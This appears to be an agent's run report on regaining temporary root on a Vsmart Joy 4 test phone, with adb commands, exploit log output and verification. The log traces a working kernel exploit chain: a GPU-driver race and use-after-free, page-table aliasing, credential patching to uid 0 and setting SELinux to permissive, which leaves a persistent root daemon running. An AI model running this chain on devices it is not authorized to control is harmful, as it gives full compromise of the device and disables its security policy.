# r2_40 — Phone temp-root re-establishment (Vsmart Joy 4 `juniper`, serial BKG00129482)

Date: 2026-12-20 ~15:36–15:40 local (UTC+5). Phone NOT rebooted (same boot_id `df7201fe-…`).
Result: **root re-established on the first exploit run (0 reboots)**. Daemon PID **15323**, socket `juniper_rootd`.

## 1. Pre-state (daemon down, phone up ~50495 s)

```
$ adb devices
List of devices attached
BKG00129482     device

$ adb shell 'cat /proc/uptime; cat /proc/sys/kernel/random/boot_id; id; uname -a'
50495.34 385796.30
df7201fe-ded1-4124-bedf-411f8987043e
uid=2000(shell) gid=2000(shell) groups=2000(shell),1004(input),1007(log),1011(adb),1015(sdcard_rw),1028(sdcard_r),3001(net_bt_admin),3002(net_bt),3003(inet),3006(net_bw_stats),3009(readproc),3011(uhid) context=u:r:shell:s0
Linux localhost 4.14.117-perf+ #1 SMP PREEMPT Tue Dec 8 18:34:52 +07 2020 aarch64

$ adb shell 'ls -la /data/local/tmp/juniper_root*; tail /data/local/tmp/juniper_root_diag.log; cat /data/local/tmp/juniper_root.creds'
-rwxr-xr-x 1 shell shell 1393232 2026-12-20 01:49 /data/local/tmp/juniper_root
-rw-r--r-- 1 root  root       94 2026-12-20 03:21 /data/local/tmp/juniper_root.creds
-rw-r--r-- 1 root  root      170 2026-12-20 03:21 /data/local/tmp/juniper_root_diag.log
-rwxr-xr-x 1 shell shell 1393144 2026-12-20 01:33 /data/local/tmp/juniper_root_v2
-rwxr-xr-x 1 shell shell 1393232 2026-12-20 01:49 /data/local/tmp/juniper_root_v3
-rw-rw-rw- 1 shell shell       0 2026-12-18 01:36 /data/local/tmp/juniper_rootd.log
--- diag log ---
recv_fds failed errno=126
daemon start pid=19144 uid=0 listener=3
daemon start pid=1900 uid=0 listener=3
recv_fds failed errno=71
daemon start pid=21120 uid=0 listener=3
--- creds ---
phase=daemon uid=0 euid=0 gid=0 egid=0 pid=21120 boot_id=df7201fe-ded1-4124-bedf-411f8987043e

$ adb shell 'ps -A | grep juniper; /data/local/tmp/juniper_root su -c id'
no_juniper_proc
vsmart root daemon unavailable: Connection refused
```

Note: the daemon that was alive before this task (PID 21120, started 03:21) had left **no crash / recv_fds line** in the diag log; nothing in the surviving dmesg ring (`dmesg | grep -i 21120` → empty) explains its death. The ring buffer had wrapped (current dmesg started at uptime 38557), so any older log evidence is gone. No visible cause; the diag log's `recv_fds failed errno=126` (ENOKEY, old client/fscrypt) and `errno=71` (EPROTO, old client binary vs daemon) are from earlier sessions per `TEMP_ROOT_v3_NOTES.md`, not new.

## 2. Exploit run (attempt 1 — succeeded, no reboot needed)

Command: `adb shell 'cd /data/local/tmp && ./juniper_root'` — exit code 0. Full raw log saved at
`agents_out/r2_40_run1.log`. Key lines:

```
pid=32348 attempts=20 delay_us=10
attempt=1
overlap=FAILED errno=19 bogus_result=-1 bogus_errno=12 ids=1/2/3
RACE_WON attempt=1 delay_us=10
MEMORY_PRESSURE_START mb=768
MEMORY_PRESSURE_DONE
UAF_FREED spraying_tasks=13600
GPU_WRITE_SELFTEST_PASS
MMAP_SPRAY_DONE count=12000
SCAN_START pages=65540
TASK_FOUND pid=12310 gpu_va=0x70096e000 task=0xffffffc05ac4d000 child_self=0xffffffc05ac4d688 thread_self=0xffffffc05ac4d718 slide=0x0
PT_CANDIDATE=0 gpu_va=0x70d350000 flags=0xf53,0xf53
SPRAY_CLEANUP_EARLY
PTE_ALIAS_FOUND candidate=0 target=0x278801000
LINEAR_MAP_CALIBRATION kimage_voffset=0xffffff7fc8000000 memstart_addr=0x40000000
CRED_PHYS cred=0xffffffc05acd7180 phys=0x9acd7000
CRED_DUMP usage=2 uid=2000 gid=2000 suid=2000 sgid=2000 euid=2000 egid=2000 fsuid=2000 fsgid=2000
CRED_DUMP caps inh=0x0 perm=0x0 eff=0x0 bset=0xc0 amb=0x0
CRED_DUMP session_kr=0xffffffc0f1d77900 proc_kr=0x0 thread_kr=0x0 rka=0x0 sec=0xffffffc05ad22d80 user=0xffffffc052eca880 user_ns=0xffffff8009e2c3f8 groups=0xffffffc01db03380
CRED_PATCH_CONFIRMED cred=0xffffffc05acd7180 uid=0 caps=0x3fffffffff session_keyring=0xffffffc0f1d77900
ROOT_STAGE uid_result=0 task=0xffffffc05ac4d000 init=0x0 cred=0xffffffc05acd7180 slide=0x0
SELINUX_PERMISSIVE_CONFIRMED
PRE_CLEANUP_DAEMON_STAGE=0 forked=0
DAEMON_STAGE=1 errno=0 forked=15323
ROOT_OK socket=juniper_rootd client=/data/local/tmp/juniper_root su -c id
ROOT_DAEMON_DETACHED
```

## 3. Verification

```
$ adb shell '/data/local/tmp/juniper_root su -c "id; getenforce"'
uid=0(root) gid=0(root) groups=0(root),1004(input),1007(log),1011(adb),1015(sdcard_rw),1028(sdcard_r),3001(net_bt_admin),3002(net_bt),3003(inet),3006(net_bw_stats),3009(readproc),3011(uhid) context=u:r:shell:s0
Permissive

$ adb shell '/data/local/tmp/juniper_root su -c "echo r2_ok > /data/local/tmp/r2_root_ok && cat /data/local/tmp/r2_root_ok"'
r2_ok

$ adb shell 'cd /data/local/tmp && ./juniper_root; echo rc=$?'
ROOT_DAEMON_ALREADY_RUNNING socket=juniper_rootd
rc=0
```

Filesystem proof (`ls -la`): `/data/local/tmp/r2_root_ok` → `-rw-rw-rw- 1 root root 6 2026-12-20 15:37` (written by root; fscrypt OK).
`/data/local/tmp/juniper_root_diag.log` (210 B) and `/data/local/tmp/juniper_root.creds` (94 B) now timestamped `2026-12-20 15:36`, owned by `root`:

```
--- /data/local/tmp/juniper_root_diag.log ---
recv_fds failed errno=126
daemon start pid=19144 uid=0 listener=3
daemon start pid=1900 uid=0 listener=3
recv_fds failed errno=71
daemon start pid=21120 uid=0 listener=3
daemon start pid=15323 uid=0 listener=3

--- /data/local/tmp/juniper_root.creds ---
phase=daemon uid=0 euid=0 gid=0 egid=0 pid=15323 boot_id=df7201fe-ded1-4124-bedf-411f8987043e
```

Process: `ps -A -o PID,USER,NAME | grep juniper` → `15323 root juniper_root`.

## 4. Collected facts

- Phone time at end: `Sun Dec 20 15:40:25 +05 2026`
- Uptime at end: `50936.55 388578.10` (pre-run `50495.34`, i.e. ~441 s of work — no reboot)
- boot_id: `df7201fe-ded1-4124-bedf-411f8987043e` (unchanged)
- Kernel: `Linux localhost 4.14.117-perf+ #1 SMP PREEMPT Tue Dec 8 18:34:52 +07 2020 aarch64`
- dmesg `grep -c -e oops -e BUG: -e WARNING`:
  - before exploit: **0** (ring buffer 11050 lines, oldest entry uptime 38557 — already wrapped past the 03:21 warnings)
  - after exploit: **3** — all three are the expected KGSL io-pgtable WARNs from this run (PID 32348):
    - `[50607.681155] WARNING: ... io-pgtable-arm.c:406 arm_lpae_map_sg+0x18c/0x3e0`
    - `[50607.681387] WARNING: ... io-pgtable-arm.c:406 __arm_lpae_map+0x1c8/0x6e0`
    - `[50607.682333] WARNING: ... io-pgtable-arm.c:826 __arm_lpae_unmap+0x84c/0x860`
    - (plus `GPU PAGE FAULT: addr = 7001FF000 pid= 32348 name=juniper_root` at 50610 — normal for the exploit)
- Cause of previous daemon death: not visible in diag log or dmesg; diag log has no crash line after `daemon start pid=21120` and dmesg has no record of pid 21120. Likely external/system kill or silent death while phone idled; cannot be confirmed from available logs.

## 5. Final state

- Root daemon: **ALIVE**, PID **15323**, uid 0, abstract socket `juniper_rootd`.
- `su -c id` → `uid=0(root)`, `getenforce` → `Permissive`, root write to `/data/local/tmp/r2_root_ok` OK.
- Idempotent re-run → `ROOT_DAEMON_ALREADY_RUNNING`.
- Attempts needed: **1** (no reboot; no `Reclaim incomplete`).
- Nothing on the phone was modified beyond the normal exploit artifacts (diag log, creds sentinel, `r2_root_ok`, `juniper_rootd` socket/daemon); no system settings changed, nothing flashed.
